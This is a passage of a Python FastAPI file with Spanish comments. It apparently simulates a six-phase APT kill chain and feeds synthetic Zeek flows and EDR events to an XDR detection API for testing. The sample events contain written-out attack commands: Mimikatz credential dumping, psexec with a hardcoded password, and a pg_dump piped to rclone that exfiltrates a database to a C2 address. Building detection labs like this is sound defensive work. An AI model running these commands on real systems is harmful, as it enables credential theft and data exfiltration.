                orig_bytes=0.0,
                resp_bytes=0.0,
                orig_pkts=450.0,
                resp_pkts=0.0,
            ),
            _build_killchain_zeek_flow(
                orig_ip=dmz_web_ip,
                resp_ip=lan_pcti_ip,
                resp_p=445,
                conn_state="S0",
                history="S",
                service="-",
                duration=0.000002,
                orig_bytes=0.0,
                resp_bytes=0.0,
                orig_pkts=450.0,
                resp_pkts=0.0,
            ),
            _build_killchain_zeek_flow(
                orig_ip=dmz_web_ip,
                resp_ip=lan_db_ip,
                resp_p=5432,
                conn_state="S0",
                history="S",
                service="-",
                duration=0.000002,
                orig_bytes=0.0,
                resp_bytes=0.0,
                orig_pkts=450.0,
                resp_pkts=0.0,
            ),
        ]
        res_p4_net = _post_xdr_api("analyze-network", phase4_discovery_flows)

        return {
            "phase": 4,
            "name": "Descubrimiento Interno Este-Oeste (DMZ ➔ LAN)",
            "route": f"{dmz_web_ip} (SRV-DMZ-INTRANET) ➔ {lan_pcti_ip} (PC-TI-ADMIN) & {lan_db_ip} (SRV-DB-PROD)",
            "ports": "22 (SSH), 445 (SMB), 5432 (PostgreSQL)",
            "mitre_tactic": "Discovery - Network Service Discovery",
            "mitre_technique": "T1046",
            "expected_severity": "Media (Amarillo)",
            "physical_trigger": "internal_probe",
            "xdr_ingest": res_p4_net.get("status", "ok"),
        }

    elif phase_num == 5:
        logger.info("[KillChain Fase 5/6] Pivoteo SSH/SMB hacia PC-TI-ADMIN (10.20.30.105) y SRV-DB-PROD (10.20.30.50)...")
        phys_lat_status = "simulated"
        try:
            r_lat = requests.post(
                f"{ATTACKER_URL}/attack/lateral-smb",
                json={"target_ip": lan_db_ip, "target_port": 445},
                timeout=2.5
            )
            phys_lat_status = f"ok (HTTP {r_lat.status_code})"
        except Exception as e:
            phys_lat_status = f"fallback ({str(e)[:60]})"

        pcti_edr_event = {
            "idempotency_key": f"killchain-edr-pcti-{int(time.time() * 1000)}-{uuid.uuid4().hex[:6]}",
            "host": "PC-TI-ADMIN",
            "ip_local": lan_pcti_ip,
            "EventID": 1,
            "proceso": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "proceso_padre": "C:\\Program Files\\OpenSSH\\sshd.exe",
            "cmd": "powershell.exe -nop -w hidden -c \"Invoke-Mimikatz -Command 'sekurlsa::logonpasswords'; psexec.exe \\\\10.20.30.50 -u CORP\\dbadmin -p P@ssw0rd! cmd.exe\"",
            "hashes": "MD5=44d88612fea8a8f36de82e1278abb02f",
        }
        db_edr_event = {
            "idempotency_key": f"killchain-edr-db-{int(time.time() * 1000)}-{uuid.uuid4().hex[:6]}",
            "host": "SRV-DB-PROD",
            "ip_local": lan_db_ip,
            "EventID": 1,
            "proceso": "C:\\Windows\\System32\\cmd.exe",
            "proceso_padre": "C:\\Windows\\PSEXESVC.EXE",
            "cmd": "cmd.exe /c powershell.exe -nop -w hidden -c \"pg_dump -U postgres corp_prod > C:\\Temp\\db_dump.sql; rclone.exe copy C:\\Temp\\db_dump.sql c2_ssh:185.15.2.2\"",
            "hashes": "MD5=44d88612fea8a8f36de82e1278abb02f",
        }
        res_p5_edr = _post_xdr_api("analyze-endpoint", [pcti_edr_event, db_edr_event])

        phase5_lateral_flows = [
            _build_killchain_zeek_flow(
                orig_ip=dmz_web_ip,
                resp_ip=lan_pcti_ip,
                resp_p=22,
                conn_state="SF",
                history="ShADadFf",
                service="ssh",
                duration=1.45,
                orig_bytes=88500.0,
                resp_bytes=4200.0,
                orig_pkts=110.0,
                resp_pkts=45.0,
            ),
            _build_killchain_zeek_flow(
                orig_ip=dmz_web_ip,
                resp_ip=lan_pcti_ip,
                resp_p=445,
                conn_state="SF",
                history="ShADadFf",
                service="smb",
                duration=1.60,
                orig_bytes=96400.0,
                resp_bytes=3800.0,
                orig_pkts=120.0,
                resp_pkts=48.0,
            ),
            _build_killchain_zeek_flow(
                orig_ip=lan_pcti_ip,
                resp_ip=lan_db_ip,
                resp_p=445,
                conn_state="SF",
                history="ShADadFf",
                service="smb",
                duration=1.75,
                orig_bytes=114000.0,
                resp_bytes=5100.0,
                orig_pkts=140.0,
                resp_pkts=56.0,
            ),
            _build_killchain_zeek_flow(
                orig_ip=dmz_web_ip,
                resp_ip=lan_db_ip,
                resp_p=445,
                conn_state="SF",
                history="ShADadFf",
                service="smb",
                duration=1.50,
                orig_bytes=94000.0,
                resp_bytes=4100.0,
                orig_pkts=115.0,
                resp_pkts=44.0,
            ),
        ]
        res_p5_net = _post_xdr_api("analyze-network", phase5_lateral_flows)

        return {
            "phase": 5,
            "name": "Movimiento Lateral (SSH :22 + SMB :445) & Mimikatz",
            "route": f"{dmz_web_ip} (DMZ) ➔ {lan_pcti_ip} (PC-TI-ADMIN) ➔ {lan_db_ip}:445 (SRV-DB-PROD)",
            "ports": "22 (SSH), 445 (SMB) + Sysmon EventID 1 (Mimikatz & PsExec)",
            "mitre_tactic": "Lateral Movement - Lateral Tool Transfer / Execution",
            "mitre_technique": "T1570 / T1059.001 (Software: S0002 Mimikatz, S0029 PsExec)",
            "expected_severity": "Crítica (Rojo)",
            "physical_trigger": phys_lat_status,
            "xdr_ingest": f"edr={res_p5_edr.get('status')}, net={res_p5_net.get('status')}",
        }

    else:
        logger.info("[KillChain Fase 6/6] Exfiltración de Base de Datos desde SRV-DB-PROD (10.20.30.50) hacia WAN C2 (185.15.2.2:22)...")
        phase6_exfil_flows = [
            _build_killchain_zeek_flow(
                orig_ip=lan_db_ip,
                resp_ip=attacker_ip,
                resp_p=22,
                conn_state="SF",
                history="ShADadFf",
                service="ssh",
                duration=3.80,
                orig_bytes=485000.0,
                resp_bytes=3200.0,
                orig_pkts=380.0,
                resp_pkts=95.0,
            ),
            _build_killchain_zeek_flow(
                orig_ip=lan_pcti_ip,
                resp_ip=attacker_ip,
                resp_p=22,
                conn_state="SF",
                history="ShADadFf",
                service="ssh",
                duration=2.40,
                orig_bytes=215000.0,
                resp_bytes=2100.0,
                orig_pkts=190.0,
                resp_pkts=55.0,
            ),
        ]
        res_p6_net = _post_xdr_api("analyze-network", phase6_exfil_flows)

        return {
            "phase": 6,
            "name": "Exfiltración de Base de Datos Crítica por Túnel SSH (:22)",
            "route": f"{lan_db_ip} (SRV-DB-PROD) & {lan_pcti_ip} (PC-TI-ADMIN) ➔ {attacker_ip}:22 (WAN C2)",
            "ports": "22 (SSH/SFTP Transferencia 485 KB)",
            "mitre_tactic": "Command and Control - File Transfer Protocols",
            "mitre_technique": "T1071.002 (Software: S0638 Rclone / S0154 Cobalt Strike)",
            "expected_severity": "Crítica (Rojo - AISLAMIENTO_TOTAL_DEL_HOST)",
            "physical_trigger": "exfil_stream_dispatched",
            "xdr_ingest": res_p6_net.get("status", "ok"),
        }


@app.post("/api/attack/full-killchain/phase/{phase_num}")
def attack_full_killchain_single_phase(phase_num: int):
    """Ejecuta una fase individual (1 a 6) del escenario de Ataque Completo APT."""
    if phase_num < 1 or phase_num > 6:
        return {"status": "error", "message": f"Fase inválida ({phase_num}). Debe estar entre 1 y 6."}
    phase_data = _execute_killchain_phase(phase_num)
    return {
        "status": "success",
        "phase": phase_num,
        "total_phases": 6,
        "phase_report": phase_data,
    }


@app.post("/api/attack/full-killchain")
def attack_full_killchain(delay_seconds: float = 2.5):
    """
    Orquesta el escenario de Ciberataque Completo APT (Cyber Kill Chain de 6 Fases)
    de forma progresiva con un delay controlado (<= 3.0 segundos) entre cada fase:
      - Fase 1: Reconocimiento Activo (Escaneo de puertos TCP SYN 22, 25, 80, 445, 5432 desde 185.15.2.2 a DMZ) -> T1595 (Verde/Baja)
      - Fase 2: Spearphishing SMTP con enlace y adjunto malicioso (185.15.2.2 -> CORP-MAIL 172.16.0.20:25) -> T1566.002 / T1071.003
      - Fase 3: Explotación de Vulnerabilidad en Puerto SSH (:22) y RCE PowerShell en SRV-DMZ-INTRANET (172.16.0.10) -> T1071.002 / T1059.001 / S0154
      - Fase 4: Descubrimiento Interno Este-Oeste (172.16.0.10 -> PC-TI-ADMIN 10.20.30.105 y SRV-DB-PROD 10.20.30.50) -> T1046 (Amarillo/Media)
      - Fase 5: Movimiento Lateral (SSH :22 + SMB :445) y Volcado de Credenciales Mimikatz (172.16.0.10 -> 10.20.30.105 -> 10.20.30.50) -> T1570 / S0002
      - Fase 6: Exfiltración de Base de Datos Crítica por Túnel SSH (:22) (SRV-DB-PROD 10.20.30.50 -> WAN C2 185.15.2.2) -> T1071.002 / S0638
    """
    eff_delay = max(0.5, min(3.0, float(delay_seconds)))
    logger.info(f"Iniciando Escenario de Ataque Completo APT progresivo (6 Etapas, delay={eff_delay}s entre fases)...")
    attacker_ip = "185.15.2.2"
    dmz_web_ip = WEB_SRV_IP
    dmz_erp_ip = WEB_ERP_IP
    dmz_mail_ip = MAIL_SRV_IP
    lan_pcti_ip = "10.20.30.105"
    lan_db_ip = DB_INTERNAL_IP

    phases_report = []
    for p_num in range(1, 7):
        p_res = _execute_killchain_phase(p_num)
        phases_report.append(p_res)
        if p_num < 6:
            time.sleep(eff_delay)

    return {
        "status": "success",
        "scenario": "Ataque Completo APT: Cyber Kill Chain Multi-Fase (6 Etapas)",
        "delay_between_phases_s": eff_delay,
        "message": (
            "Ataque Completo APT (6 Fases) ejecutado progresivamente: Reconocimiento (T1595) ➔ Spearphishing SMTP (T1566.002) ➔ "
            "Explotación SSH :22 & RCE (T1071.002 / T1059.001) ➔ Descubrimiento Interno LAN (T1046) ➔ "
            "Movimiento Lateral SSH/SMB & Mimikatz (T1570 / S0002) ➔ Exfiltración DB Crítica (10.20.30.50 ➔ 185.15.2.2:22)."
        ),
        "affected_nodes": [
            {"hostname": "PARTNER-EXT / Atacante", "ip": attacker_ip, "segment": "WAN", "role": "Origen C2 & Exfiltración"},
            {"hostname": "CORP-MAIL", "ip": dmz_mail_ip, "segment": "DMZ", "role": "Acceso Inicial Spearphishing (:25)"},
            {"hostname": "SRV-DMZ-INTRANET", "ip": dmz_web_ip, "segment": "DMZ", "role": "Paciente Cero Explotado vía SSH (:22)"},
            {"hostname": "SRV-DMZ-ERP", "ip": dmz_erp_ip, "segment": "DMZ", "role": "Objetivo de Escaneo Perimetral"},
            {"hostname": "PC-TI-ADMIN", "ip": lan_pcti_ip, "segment": "LAN", "role": "Pivote Administrativo & Robo de Credenciales (Mimikatz)"},
            {"hostname": "SRV-DB-PROD", "ip": lan_db_ip, "segment": "LAN", "role": "Activo Crítico Comprometido por SMB (:445) & Exfiltrado"},
        ],
        "phases": phases_report,
    }
